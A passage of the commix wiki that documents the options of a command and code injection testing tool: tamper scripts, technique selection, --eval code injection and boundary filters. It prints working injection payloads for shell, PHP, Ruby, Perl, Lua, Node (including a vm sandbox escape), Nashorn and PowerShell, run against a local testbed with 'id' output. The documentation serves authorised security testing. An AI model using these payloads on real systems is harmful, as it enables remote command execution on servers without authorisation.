Do you want commix to try again in case a dollar sign ('$') is being filtered (e.g. by using a tamper script that substitutes through backticks instead)? [Y/n] Y
[info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

It is not asked where the substitution is not the shell's to make - `cmd.exe` has no backtick, and an interpreter is handed a program rather than a shell line. What any of these retries switches to belongs to the parameter it was taken on: the next parameter is tested from the plain space and `$( )` again, unless the script was named with `--tamper`.

> [!NOTE]
> - Combinations that would corrupt each other's output are rejected up front, with a message naming both scripts.
> - Single-quoted parts of a payload and shell keywords are left untouched, since rewriting either would stop the payload from running.
> - Providing this option settles the matter wherever commix would otherwise reach for a script itself - a detected WAF/IPS, or a filter it could not get a payload past: it keeps to the scripts given here rather than adding any of its own on top.
> - A whitespace character picked by a script (e.g. `${IFS}`) suits the operating system it was picked for, so with multiple targets the choice is made again for each one.
> - The payload printed in the summary at the end is the one of record - the payload as it was
>   built, before the scripts rewrote it. That is what the session stores and what a resumed
>   run replays, since what a script writes belongs to the run it was loaded in: a variable
>   name drawn at random this time is not the name the next run draws. To see what actually
>   went on the wire, run with `-v` (verbosity 1 and above prints each payload as it is sent).
> - A script reached for on its own belongs to the parameter it was reached for, and is dropped before the next one is tested - what got past one parameter's filter says nothing about the next, and a substitute carried over is one more thing the next filter may block.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/no_space.php" --data="addr=127.0.0.1" --tamper="space2ifs,randomcase"
```

**PoC:** the filter that strips spaces is bypassed, and the found injection point is still reported:
```text
[info] POST parameter 'addr' appears to be injectable via time-based blind command injection technique.
```

> [!NOTE]
> - A tamper script that cannot be imported ends the run with its error. Lists may be separated by `,`, `;` or `|`.

### Select technique(s) to use during testing
Option: `--technique=TECH`

By default, commix tests all available command injection techniques to maximize the chances of detection. This option allows you to specify one or more particular injection techniques to use during the scan, tailoring the testing process to the target’s environment, defenses, or your preferred strategy. Selecting specific techniques can optimize scan speed and reduce noise when you have prior knowledge about the target’s behavior.

The letters below name the technique - how execution is proven. What is being injected into is chosen separately: command injection by default, or code injection with [`--eval`](https://github.com/commixproject/commix/wiki/Usage#test-for-code-injection). The two combine, so `--eval --technique="r"` looks for code injection and proves it results-based.

A technique is named for how its result comes back; what it reached is the injection type, reported alongside it and selectable on its own with [`--type`](https://github.com/commixproject/commix/wiki/Usage#select-injection-types-to-use-during-testing).

**Τechniques:**
- `(R)esults-based`: The output of an injected command is reflected directly in the server’s HTTP response, and read back from it. It is reported as a `classic` injection type. It is the most straightforward injection method, allowing immediate verification of successful command execution by analyzing the HTTP response content. For example, injecting `id` and observing the user and group information directly in the response body. This technique is highly effective when the vulnerable application does not sanitize or suppress command output in its responses.
- `(B)oolean-based`: No command output reaches the response at all; instead the target is made to branch on the command it ran, and execution is proven by which of two page states the response falls into - matched with [`--string`, `--not-string`, `--regexp` or `--code`](https://github.com/commixproject/commix/wiki/Usage#say-what-a-true-answer-looks-like), or calibrated automatically when none of those is given. It is reported as a `blind` injection type. Unlike the time-based technique it needs no delay and no clock, at the cost of needing a page that visibly differs between the two branches.
- `(T)ime-based`: This technique does not rely on visible output; instead, it exploits blind injection by conditionally delaying the server's response. Payloads typically use commands (like `sleep` or `timeout`) to introduce measurable delays when specific conditions are met. By observing variations in response times, attackers can infer system behavior, evaluate boolean conditions, or extract data one bit at a time. Although inherently slower due to its indirect feedback mechanism, this approach is highly effective in restrictive environments where standard output channels are filtered, suppressed, or entirely unavailable.
- `(F)ile-based`: This `blind` injection technique writes the output of executed commands to a file on the server's filesystem, which is then read back to confirm successful execution. It requires a writable path on the server - named with [`--web-root`](https://github.com/commixproject/commix/wiki/Usage#set-web-server-document-root-directory-for-file-operations), [worked out from the target](https://github.com/commixproject/commix/wiki/Usage#choosing-a-document-root-when-none-is-given) where a technique whose output comes back is already confirmed, or chosen from the candidates offered where it cannot be. When the file can be placed under the web server's document root, it is retrieved over HTTP. When this is not possible - due to file system restrictions, permission issues, or unknown writable locations - the payload falls back to a temporary directory (e.g., `/tmp`, `/var/tmp`, or `C:\Windows\Temp`) and the output is recovered through response delays instead. Both cases are reported as `File-based`; where the output file lives is a mechanism of the technique, not a technique of its own. It is particularly useful when direct command output is suppressed but file I/O is allowed.

> [!NOTE]
> - You can specify one or multiple techniques (e.g., `--technique="rt"`), with or without separating commas, in any case.
> - `E` and `O` are not among them: code injection is asked for with `--eval` and the out-of-band channel with `--oob`, each of which combines with any technique.
> - `C` named the first of them before it was renamed after how its result comes back, and is still read as `R`.
> - Combining techniques allows for a more comprehensive and flexible injection testing strategy.
> - For comprehensive details on each technique, including usage examples and requirements, refer to the [Techniques](https://github.com/commixproject/commix/wiki/Techniques) wiki.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --technique="rtf"
```

**PoC:** only the three named techniques run, skipping boolean-based entirely:
```text
[info] Testing the results-based classic command injection technique, please wait... (done)
[info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
[info] Testing the time-based blind command injection technique, please wait.... (done)
[info] GET parameter 'addr' appears to be injectable via time-based blind command injection technique.
[info] Testing the file-based blind command injection technique, please wait...
[info] Continue testing the file-based blind command injection technique, please wait... (done)
[info] GET parameter 'addr' appears to be injectable via file-based blind command injection technique.
```

### Select injection type(s) to use during testing
Option: `--type=TYPE`

Where [`--technique`](https://github.com/commixproject/commix/wiki/Usage#select-techniques-to-use-during-testing) names how a result comes back, this option names what the result is - the injection type a finding is reported as - and runs every technique that reports it. It is the shorter way to ask for a whole class of technique when the distinction that matters is whether output is visible at all.

**Τypes:**
- `(C)lassic`: the injected command's output reaches the HTTP response, so it is read straight out of it. Reported as a `classic` injection type, and reached by the results-based technique alone.
- `(B)lind`: no command output reaches the response, so execution is proven by what the target does instead of by what it says - which of two page states it falls into, a delay, or a file written and read back. Reported as a `blind` injection type, and reached by the boolean-based, time-based and file-based techniques.

> [!NOTE]
> - You can specify one or both types (e.g., `--type="cb"`), with or without separating commas, in any case.
> - This option and `--technique` cannot be used together - either name the techniques or name the type they report.
> - `--type="c"` is the same as `--technique="r"`, and `--type="b"` the same as `--technique="btf"`.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --type="b"
```

**PoC:** results-based is skipped, and the blind techniques run in its place - boolean-based, then time-based:
```text
[info] GET parameter 'addr' appears to be injectable via boolean-based blind command injection technique.
[info] GET parameter 'addr' appears to be injectable via time-based blind command injection technique.
```

### Test for code injection
Option: `--eval[=LANG]`

commix tests for command injection by default. This switch points the same techniques at code the application evaluates at runtime instead, through `eval()` or a function like it (e.g. `assert()`, or `preg_replace()` with the `/e` modifier in `PHP`). What is injected changes; how execution is proven does not, so this combines with [`--technique`](https://github.com/commixproject/commix/wiki/Usage#select-techniques-to-use-during-testing).

Given on its own it covers every language that is supported - currently `php`, `python`, `ruby`, `javascript`, `powershell`, `perl` and `lua`. Naming one (e.g. `--eval="php"`) limits it to that language; short names are accepted, so `--eval="py"` and `--eval="python"` are the same, as they are for [`--interpreter`](https://github.com/commixproject/commix/wiki/Usage#use-an-alternative-interpreter-for-payloads) - `--eval="rb"`/`--eval="ruby"`, `--eval="js"`/`--eval="javascript"`, `--eval="ps"`/`--eval="powershell"` and `--eval="pl"`/`--eval="perl"` likewise - `lua` is short enough that it needs no abbreviation of its own.

> [!NOTE]
> - Every technique reaches the code injection sink, so `--eval` on its own tests all of them - results-based and blind code injection - and the out-of-band channel carries whichever sink it is given too.
> - Naming none probes each supported language in turn, stopping at the first that answers, because nothing the target says identifies which language is evaluating the string. Where the heuristic recognises one, the techniques that follow speak that one rather than searching again - so the cost of the sweep is paid once, in the heuristic, and not again per technique.
> - When the heuristic test sees a parameter reaching such a function and this switch was not given, commix says so and asks whether to test for it; answering no carries on with the command injection tests. Answering yes tests that parameter for code injection, and any later one the heuristic sees reaching such a function too, without asking again; every other parameter is still tested for command injection.
> - What the heuristic test takes as a sign of such a sink is the language itself answering its probe - its version, or its own error about the probe (e.g. Nashorn's `ReferenceError`). A shell's error is not one, and neither is an application failing to read the value as a number before any language saw it (e.g. Python's `ValueError: invalid literal` from `int()`).
> - A shell reads a command substitution the same way an evaluated language does, so a parameter that only reaches a shell can still answer a code injection payload. Where the parameter proves injectable and nothing identified an evaluation sink, commix says so and suggests re-running without the switch, which tells the two apart.
> - `--technique="e"` selected this before the switch existed; it is no longer accepted, and this switch replaces it.
> - Some [tamper scripts](https://github.com/commixproject/commix/wiki/Usage#available-tamper-scripts) apply to an evaluation sink alone, rewriting the function a payload calls rather than the command it runs - `phphexname`, `phpconcat` and `phpserverheaders` for `PHP`, `pyhexname` for `Python`. They are skipped where the sink is a shell.
> - A sink evaluated by `preg_replace()`'s `e` modifier reads its replacement for backreferences before it evaluates anything, so a payload reaches it with every `\` it is written with already spent: a command written `printf '\141\142\143'` arrived as `printf '123'`. `phpregreplace` writes them so they arrive as themselves, and is only needed for that shape of sink.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/eval.php?user=test" --eval=php
```

**PoC:** the boolean-based check calibrates its own string automatically, then the time-based and file-based techniques confirm the same `eval()` sink:
```text
[info] GET parameter 'user' appears to be injectable via boolean-based blind code injection technique (with --string="Hello, test!").
[info] GET parameter 'user' appears to be injectable via time-based blind code injection technique.
```

The same sink reached through `preg_replace()`'s `e` modifier, where the pattern is the parameter
carrying the modifier and the replacement is what gets evaluated:

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/preg_replace.php?replace=/.%2B/e&with=1" -p with --eval=php --tamper=phpregreplace
```

> [!NOTE]
> - The sink replaces the whole of what it was given, so the payload stands in place of the
>   parameter's own value rather than behind it, and the page a true answer returns is a page of
>   its own rather than the one that value returns. The boolean-based check calibrates on the two
>   answers themselves and reports the string it learned (`--string="<b></b>"`), which is what the
>   next run can be told instead of learning it again.
> - A tamper script is what this sink needs, and any tamper script at all moves the `PHP` payload
>   onto the backtick operator, which the interpreter reads before the shell does. A `$`, a backtick
>   or a backslash of the command's own is written for that reading, so the shell is handed the
>   character either way - the same holds for `--eval=ruby`, whose own operator reads `#{...}` in
>   the same place.

**PoC (verified against `http://localhost:8080`):**
```text
Identified the following injection point(s) with a total of 206 HTTP(S) requests:
Parameter: with (GET)
 * Technique: Results-based
 * Type: Classic code injection
 * Payload: print(`echo	HBWMAU`.`echo	$((92+90))`.`echo	HBWMAU`.`echo	HBWMAU`)
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

`ruby` reaches the same shape of sink through Ruby's own `eval`:

```bash
python commix.py --url="http://commix-testbed/scenarios/ruby/eval.rb" --data="user=test" --eval=ruby --technique=r --os-cmd="id"
```

**PoC (verified against `http://localhost:8080`):**
```text
Identified the following injection point(s) with a total of 14 HTTP(S) requests:
Parameter: user (POST)
 * Technique: Results-based
 * Type: Classic code injection
 * Payload: test'+`echo XGTIFG`+`echo $((0+71))`+`echo XGTIFG`+`echo XGTIFG`+'
Web application technology: 'Apache 2.4.7, RB'
Command shell type: 'POSIX'
[info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

`perl` reaches the same shape of sink through Perl's own `eval`:

```bash
python commix.py --url="http://commix-testbed/scenarios/perl/eval.pl" --data="user=test" --eval=perl --technique=r --os-cmd="id"
```

> [!NOTE]
> Perl's own double-quoted strings and backticks interpolate a bare `$name`/`@array`, including the
> handful of one-punctuation-character special variables (`$(`, `$0`, ...) - so the grammar embeds
> a payload's command inside `${\"..."}`, interpolating one Perl expression's own value as-is rather
> than reading its text for more of either to interpolate.

**PoC (verified against `http://localhost:8080`):**
```text
Identified the following injection point(s) with a total of 12 HTTP(S) requests:
Parameter: user (POST)
 * Technique: Results-based
 * Type: Classic code injection
 * Payload: test'.`${\"echo RXVTKZ"}`.`${\"echo $((87+78))"}`.`${\"echo RXVTKZ"}`.`${\"echo RXVTKZ"}`.'
Web application technology: 'Apache 2.4.7, PL'
Command shell type: 'POSIX'
[info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

`lua` reaches the same shape of sink, compiled and run with `load`/`loadstring`:

```bash
python commix.py --url="http://commix-testbed/scenarios/lua/eval.lua" --data="user=test" --eval=lua --technique=r --os-cmd="id"
```

> [!NOTE]
> Lua strings never interpolate anything they hold - no `$name` the way Perl reads one, no `#{}` the
> way Ruby does - so the grammar embeds a payload's command straight into `io.popen("...")` with
> nothing but its own backslash and closing quote escaped. The one thing this grammar does have to
> guard is `..` itself: it binds tighter than `and`/`or`, so halt()'s own stand-in for a ternary is
> wrapped whole, or the payload's own concatenation around it would reach past the `or` into just
> one side of it.

**PoC (verified against `http://localhost:8080`):**
```text
Identified the following injection point(s) with a total of 10 HTTP(S) requests:
Parameter: user (POST)
 * Technique: Results-based
 * Type: Classic code injection
 * Payload: test'..io.popen("echo PANQUC"):read("*a")..io.popen("echo $((53+28))"):read("*a")..io.popen("echo PANQUC"):read("*a")..io.popen("echo PANQUC"):read("*a")..'
Web application technology: 'Apache 2.4.7, LUA'
Command shell type: 'POSIX'
[info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

`javascript` reaches the same shape of sink through Node's own `eval`. This one scenario is served
by its own Node process on a different port from the rest of the testbed, not by its Apache - the
base image's glibc predates any Node build that would still run there:

```bash
python commix.py --url="http://localhost:8087/" --data="user=test" --eval=javascript --technique=r --os-cmd="id"
```

**PoC (verified against `http://localhost:8087`):**
```text
Identified the following injection point(s) with a total of 14 HTTP(S) requests:
Parameter: user (POST)
 * Technique: Results-based
 * Type: Classic code injection
 * Payload: test'+require("child_process").spawnSync("echo HGQECS",{shell:true}).stdout.toString()+require("child_process").spawnSync("echo $((33+91))",{shell:true}).stdout.toString()+require("child_process").spawnSync("echo HGQECS",{shell:true}).stdout.toString()+require("child_process").spawnSync("echo HGQECS",{shell:true}).stdout.toString()+'
Command shell type: 'POSIX'
[info] Executing operating system command: 'id'.
Execution output: 'uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)'
```

The same grammar also reaches a Node sink that is not a plain `eval()`: one evaluating inside a `vm`
sandbox, where `require` is simply not among the globals the sandbox was given. What the sandbox
cannot take away is the prototype chain of the values passed into it, so a function constructor
reached through it returns one compiled outside the sandbox, where `process` is in scope again -
which is what [`--tamper=jsvmescape`](https://github.com/commixproject/commix/wiki/Usage#available-tamper-scripts)
writes in `require()`'s place:

```bash
python commix.py --url="http://localhost:8087/vm-sandbox" --data="rule=0" --eval=javascript --tamper=jsvmescape --technique=r --os-cmd="id"
```

**PoC (verified against `http://localhost:8087`):**
```text
Identified the following injection point(s) with a total of 25 HTTP(S) requests:
Parameter: rule (POST)
 * Technique: Results-based
 * Type: Classic code injection
 * Payload: 0+this.constructor.constructor("return process")().mainModule.require("child_process").spawnSync("echo GUPYQI",{shell:true}).stdout.toString()+this.constructor.constructor("return process")().mainModule.require("child_process").spawnSync("echo $((87+6))",{shell:true}).stdout.toString()+this.constructor.constructor("return process")().mainModule.require("child_process").spawnSync("echo GUPYQI",{shell:true}).stdout.toString()+this.constructor.constructor("return process")().mainModule.require("child_process").spawnSync("echo GUPYQI",{shell:true}).stdout.toString()
[info] Executing operating system command: 'id'.
Execution output: 'uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)'
```

The same `javascript` grammar also reaches a sink that is not Node at all: Java's own Nashorn engine
parses the same syntax. That scenario is served by its own JDK process on another port again, for a
reason of its own - Nashorn shipped with the JDK from 8 to 14 and was removed in 15, while the newest
JDK the testbed's base image can install is 7, which never had it. Two of the things the grammar
writes are newer than the ECMAScript version Nashorn implements, and `require()` resolves to nothing
outside Node, so this sink is reached with [`--tamper=nashornexec`](https://github.com/commixproject/commix/wiki/Usage#available-tamper-scripts):

```bash
python commix.py --url="http://localhost:8088/" --data="rule=1" --eval=javascript --tamper=nashornexec --technique=r --os-cmd="id"
```

**PoC (verified against `http://localhost:8088`):**
```text
Identified the following injection point(s) with a total of 25 HTTP(S) requests:
Parameter: rule (POST)
 * Technique: Results-based
 * Type: Classic code injection
 * Payload: 1+(function(m){function x(c){ ... }if(m=="child_process")return{execSync:x,exec:x,spawnSync:function(c){ ... }};if(m=="fs")return{readFileSync:function(p){ ... }};})("child_process").spawnSync("echo ULHUEA",{shell:true}).stdout.toString()+ ...
[info] Executing operating system command: 'id'.
Execution output: 'uid=0(root) gid=0(root) groups=0(root)'
```

> [!NOTE]
> The shim above is written out once per command the payload runs, so the real payload carries four
> copies of it - abbreviated here, since nothing after the first adds anything to read.

`powershell` reaches a PowerShell `Invoke-Expression` sink the same way. It is the one language here
where `Invoke-Expression` is not how the grammar itself runs a command: that cmdlet reads a string as
PowerShell's own syntax, not as a pass-through to whatever shell the target's default one is, so a
command built for that shell (`cmd.exe`'s `for /f` loops, or a POSIX one's `$(...)`) is shelled out to
directly instead (`cmd /c` on Windows; elsewhere `/bin/sh` is started and handed the command on its
input, its output read straight off the pipe - collected through `Out-String` instead, every line
break came back rewritten and a carriage return of the output's own was lost). It is also the one language whose
comparison operators are worded (`-eq`, `-ne`, ...) rather than symbolic (`==`, `!=`, ...), which the
boolean-based, time-based and tempfile-based techniques now ask each grammar for by name rather than
assuming:

```bash
python commix.py --url="http://TARGET/eval.ps1" --data="name=test" --eval=powershell --os-cmd="id"
```

**Verified directly against a live `Invoke-Expression` sink** (a stable multi-request PowerShell
HTTP target was not available in the environment this was built in, so the payloads below were
confirmed by feeding commix's own generated strings straight into PowerShell 7, rather than captured
from a full CLI run):

```text
Boolean-based, condition true:  test'+$(if ([System.Text.Encoding]::UTF8.GetByteCount(($($i=New-Object Diagnostics.ProcessStartInfo;$i.FileName='/bin/sh';$i.RedirectStandardInput=$true;$i.RedirectStandardOutput=$true;$i.UseShellExecute=$false;$p=[Diagnostics.Process]::Start($i);$p.StandardInput.Write('exec 2>&1;'+'echo TAG');$p.StandardInput.Close();$p.StandardOutput.ReadToEnd())).TrimEnd([char]10)) -eq 3) { '' } else { throw 'x' })+'
  -> Hello, test!
Boolean-based, condition false: test'+$(if ([System.Text.Encoding]::UTF8.GetByteCount(($($i=New-Object Diagnostics.ProcessStartInfo;$i.FileName='/bin/sh';$i.RedirectStandardInput=$true;$i.RedirectStandardOutput=$true;$i.UseShellExecute=$false;$p=[Diagnostics.Process]::Start($i);$p.StandardInput.Write('exec 2>&1;'+'echo TAG');$p.StandardInput.Close();$p.StandardOutput.ReadToEnd())).TrimEnd([char]10)) -eq 4) { '' } else { throw 'x' })+'
  -> Exception: x
Results-based, cmd_execution:   test'+$(...'exec 2>&1;'+'echo TAG'...)+$(...'echo TAG'...)+$(...'id'...)+$(...'echo TAG'...)+$(...'echo TAG'...)+'
  -> Hello, testTAG
     TAG
     uid=0(root) gid=0(root) groups=0(root)
     TAG
     TAG
     !
```

> [!NOTE]
> - Each `$(...)` in the results-based line is the same reader the boolean-based lines carry in full,
>   abbreviated to the command it is handed. The answer keeps the output's own line breaks.
> - `('+'` / `'+'`) is the boundary this closes a single-quoted context with - the same `'` prefix
>   and suffix `--level=3` already brute-forces for every other language.
> - Time-based delays through `Start-Sleep`, and stops the page (rather than exiting the whole
>   process) by throwing where the condition does not hold - a long-running PowerShell host keeps
>   serving the next request either way, unlike one asked to exit outright.

### Skip specified injection technique(s)
Option: `--skip-technique=TECH`

This option allows you to exclude specific command injection techniques from the scanning process. By skipping techniques that are known to cause false positives, instability, or undesired side effects on the target system, you can make your testing more precise, efficient, and safer.

> [!NOTE]
> - You can skip one or multiple techniques (e.g., `--skip-technique="tf"`).

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --skip-technique="tf"
```

**PoC:** only results-based and boolean-based are found - time-based and file-based never run:
```text
Identified the following injection point(s) with a total of 18 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo UYSJFQ$((49+83))$(echo UYSJFQ)UYSJFQ;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;KKJI=$(echo QHLEVK);if [ ${#KKJI} -eq 6 ];then echo KHOBAM;fi;
```

### Select or skip the boundaries a technique is tried with
Options: `--test-filter=TEST_FILTER`, `--test-skip=TEST_SKIP`

A technique does not send one payload. It sends the same payload wrapped in every **boundary** it has - and a boundary is a combination of four things: a command separator (`;`, `&`, `&&`, `|`, `||`, a newline, a carriage return), a prefix placed before it to close whatever the value sits inside (nothing, a separator, `'`, `"`), a suffix placed after it, and the whitespace character between them. Every one of those combinations is a separate request. These two options decide which of them are sent.

This sits one level below `--technique`. That option, with `--skip-technique`, decides which techniques run; these decide what each running technique actually puts on the wire. The two are kept apart: naming a technique here is refused and points at the option for it, rather than quietly repeating or contradicting it.

- `--test-filter` sends only the boundaries that match what it is given, and nothing else.
- `--test-skip` sends everything except the boundaries that match.

**What a value is matched against.** For each boundary, commix builds a line out of the boundary's own characters - prefix, separator and suffix run together - and its whitespace character, each also in percent-encoded form. The value is searched for in that line, ignoring case:

| Value | Matches |
|---|---|
| `";"` | every boundary whose prefix, separator or suffix is a semicolon |
| `"&&"` | the `&&` boundaries, but not the single `&` ones |
| `"&"` | both the `&` and the `&&` boundaries, since one contains the other |
| `"%0a"` | the newline boundaries, matched through their encoded form |
| `"'"` | every boundary that closes a single-quoted value (level 3 only) |

Several values are given by comma, the way every other list of values is - a boundary matching any one of them counts as matched:

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --test-filter=";" --technique=r
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --test-skip="%0a" --technique=r
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --test-skip=";,&,%0a"
```

**PoC (`--technique=r` restricting the run to one technique so the request count below is meaningful on its own):** with `--test-filter=";"`, only the semicolon boundaries are sent and the point is confirmed in 7 requests rather than the dozens a full sweep costs:
```text
Identified the following injection point(s) with a total of 7 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo DJTSZR$((45+10))$(echo DJTSZR)DJTSZR;
```
`--test-skip="%0a"` still finds it, since the semicolon boundary it fell back on was never excluded:
```text
Identified the following injection point(s) with a total of 7 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo TDXGFO$((2+14))$(echo TDXGFO)TDXGFO;
```

To narrow both at once, use each option for what it is for:

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --technique="t" --test-filter="|"
```

**PoC:** the time-based technique is confirmed with a pipe-boundary payload only, since the filter left it as the sole option:
```text
Identified the following injection point(s) with a total of 49 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1|[ 6 -ne $(printf %s "LNUWZK" | wc -c) ]||sleep 5|cat>/dev/null||:
```

**When this is worth reaching for.** Where the shape of a request is constrained by something other than the target: a proxy in front of the application that rejects a newline, a value that ends up somewhere a semicolon cannot travel, or a boundary already known to work that is worth going straight back to. It also cuts the number of requests a run spends, which matters against a target being tested gently.

> [!NOTE]
> - Each value is read as a regular expression where it is one, and as the plain characters it is made of where it is not. `--test-filter="|"` therefore selects the pipe boundaries rather than matching everything, and `--test-skip="$("` is the substitution boundary rather than an error.
> - Two of the separators are a newline and a carriage return, which cannot be typed on a command line as themselves. They are matched through their encoded form, so `--test-skip="%0a"` is what drops the newline one.
> - Which boundaries exist at all is decided by `--level`: the quote prefixes and suffixes only come into play at level 3. Filtering for one the current level does not have simply leaves nothing to send.
> - A run that finds nothing while one of these is in force says so, because a boundary that was never sent cannot have been answered.

### Set maximum output length
Option: `--maxlen=MAXLEN`

This option defines the maximum length of output data to be retrieved during time-based delay injection techniques. By limiting the size of extracted data (default is `10000` characters), it helps prevent excessively long response times that could slow down the scan or cause timeouts. Using this option ensures more efficient scanning by balancing thoroughness with practical time constraints, especially when extracting large amounts of data via timing delay injection methods.

> [!NOTE]
> - Decreasing this value can speed up scans but may truncate output.
> - Increasing it may slow the scan and risk longer delays on slow or unstable targets.
> - This caps the reading, not the finding: the output's length is worked out in full first, so a
run past the cap knows how long the output really is and says so - "the output is N characters
long, and this run reads M of them" - then reads the first M. What is handed back is the start of a
length stated outright, rather than a shorter output that would read like a whole one.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --technique=t --maxlen=500 
```

**PoC (`--technique=t` isolating the time-based technique this option applies to):** runs and confirms the time-based point exactly as a plain scan would - the cap only bites once extraction actually reaches that length, which a single short command does not:
```text
Identified the following injection point(s) with a total of 45 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;VHTE=$(echo VQUXEX);VHTE1=${#VHTE};sleep $((5*(6==$VHTE1)));
```


### Set delay duration
Option: `--time-sec=SECONDS`

This option specifies the time delay used in timing delay injection payloads to measure response time differences. It defines the duration the target server is instructed to pause, enabling accurate detection of timing delay vulnerabilities.

> [!IMPORTANT]
> The option applies **only to the time-related techniques** - time-based and tempfile-based -
> because those are the two that infer the answer from how long the response takes.
> It has no effect on the results-based, file-based or out-of-band techniques, which read the output
> instead of timing it, so setting it while running only those changes nothing.

> [!NOTE]
> - The default is `0`, which means the delay is derived from the target rather than fixed: it is raised to a minimum safe delay based on the target's own measured response time, and auto-increased further if the responses turn out to be inconsistent.
> - A value you set is treated as a floor, not an override. If it is below the minimum safe delay, the safe delay is used instead and a `debug` line reports the value actually in force.
> - Before the first timing comparison, a baseline of clean response times is sampled so that a delay is judged against the target's normal latency rather than a fixed threshold.
> - The payloads count the delay in whole seconds, so the option takes a whole number: a fractional value (e.g. `2.5`) is refused on the command line rather than adjusted.
> - The one place it reaches beyond the time-related techniques is [`--url-reload`](https://github.com/commixproject/commix/wiki/Usage#reload-target-url-on-each-request): the wait before each reload is 5 seconds, or the delay where that is longer.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --time-sec=5
```

**PoC:** left unrestricted, all four techniques confirm,
the value baked straight into the sleep condition of the time-based payload, and the other three left as they would be without it:
```text
Identified the following injection point(s) with a total of 64 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo NTATIN$((56+4))$(echo NTATIN)NTATIN;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;KVZN=$(echo TCNXDG);if [ ${#KVZN} -eq 6 ];then echo UVKESD;fi;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;KVZN=$(echo USUTRU);KVZN1=${#KVZN};sleep $((5*(6==$KVZN1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;echo PKKEKZ >/var/www/html/PKKEKZ.txt;
```

### Set web server temporary directory path for file uploads
Option: `--tmp-path=PATH`

This option sets the absolute path to the temporary directory on the web server, used for file upload or write operations. It ensures that commix can correctly locate a writable directory for storing files during exploitation attempts.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --tmp-path="/tmp"
```

**PoC:** left unrestricted, all four techniques confirm.
This scenario's document root is reachable and writable, though, so the file-based technique writes
and reads its marker straight through the web root as it would without this option at all - the
named path is only ever consulted as the tempfile-based fallback, for a target whose web root
cannot be found or written to:
```text
Identified the following injection point(s) with a total of 63 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo PODAQH$((15+43))$(echo PODAQH)PODAQH;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;RRTK=$(echo UMCGTP);if [ ${#RRTK} -eq 6 ];then echo HEOUUJ;fi;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;RRTK=$(echo ACMFKN);RRTK1=${#RRTK};sleep $((5*(6==$RRTK1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;echo RLVLOO >/var/www/html/RLVLOO.txt;
```

### Set web server document root directory for file operations
Option: `--web-root=PATH`

This option defines the web server's document root directory to assist with file write or upload operations. It helps commix accurately place files within the web-accessible directory structure during exploitation.

> [!NOTE]
> - Given nothing, commix starts from the document root the recognised web server keeps by default -
>   `Apache`, `nginx`, `Microsoft-IIS`, `Tomcat`, `Jetty`, `Caddy`, `LiteSpeed`, `openresty` and
>   `lighttpd` are each known by the one they use, on the operating system that was identified. Name
>   this option where the target keeps its own somewhere else.
> - A stored finding names the document root it was found with, and that path is written into the
>   payload itself. Resuming it with a different `--web-root` cannot honour the new one by replaying
>   that payload as is - it would write to the old directory and the new one in the same request. So
>   commix drops the stored file-based finding instead and detects it again fresh, against the
>   directory just given.
> - [`--tmp-path`](https://github.com/commixproject/commix/wiki/Usage#set-web-server-temporary-directory-path-for-file-uploads),
>   [`--interpreter`](https://github.com/commixproject/commix/wiki/Usage#use-an-alternative-interpreter-for-payloads)
>   and [`--time-sec`](https://github.com/commixproject/commix/wiki/Usage#set-delay-duration) are each
>   a stored payload is built around the same way, but are not re-detected on a conflict - commix says
>   which value the stored finding uses and replays it with that, rather than leaving the value given
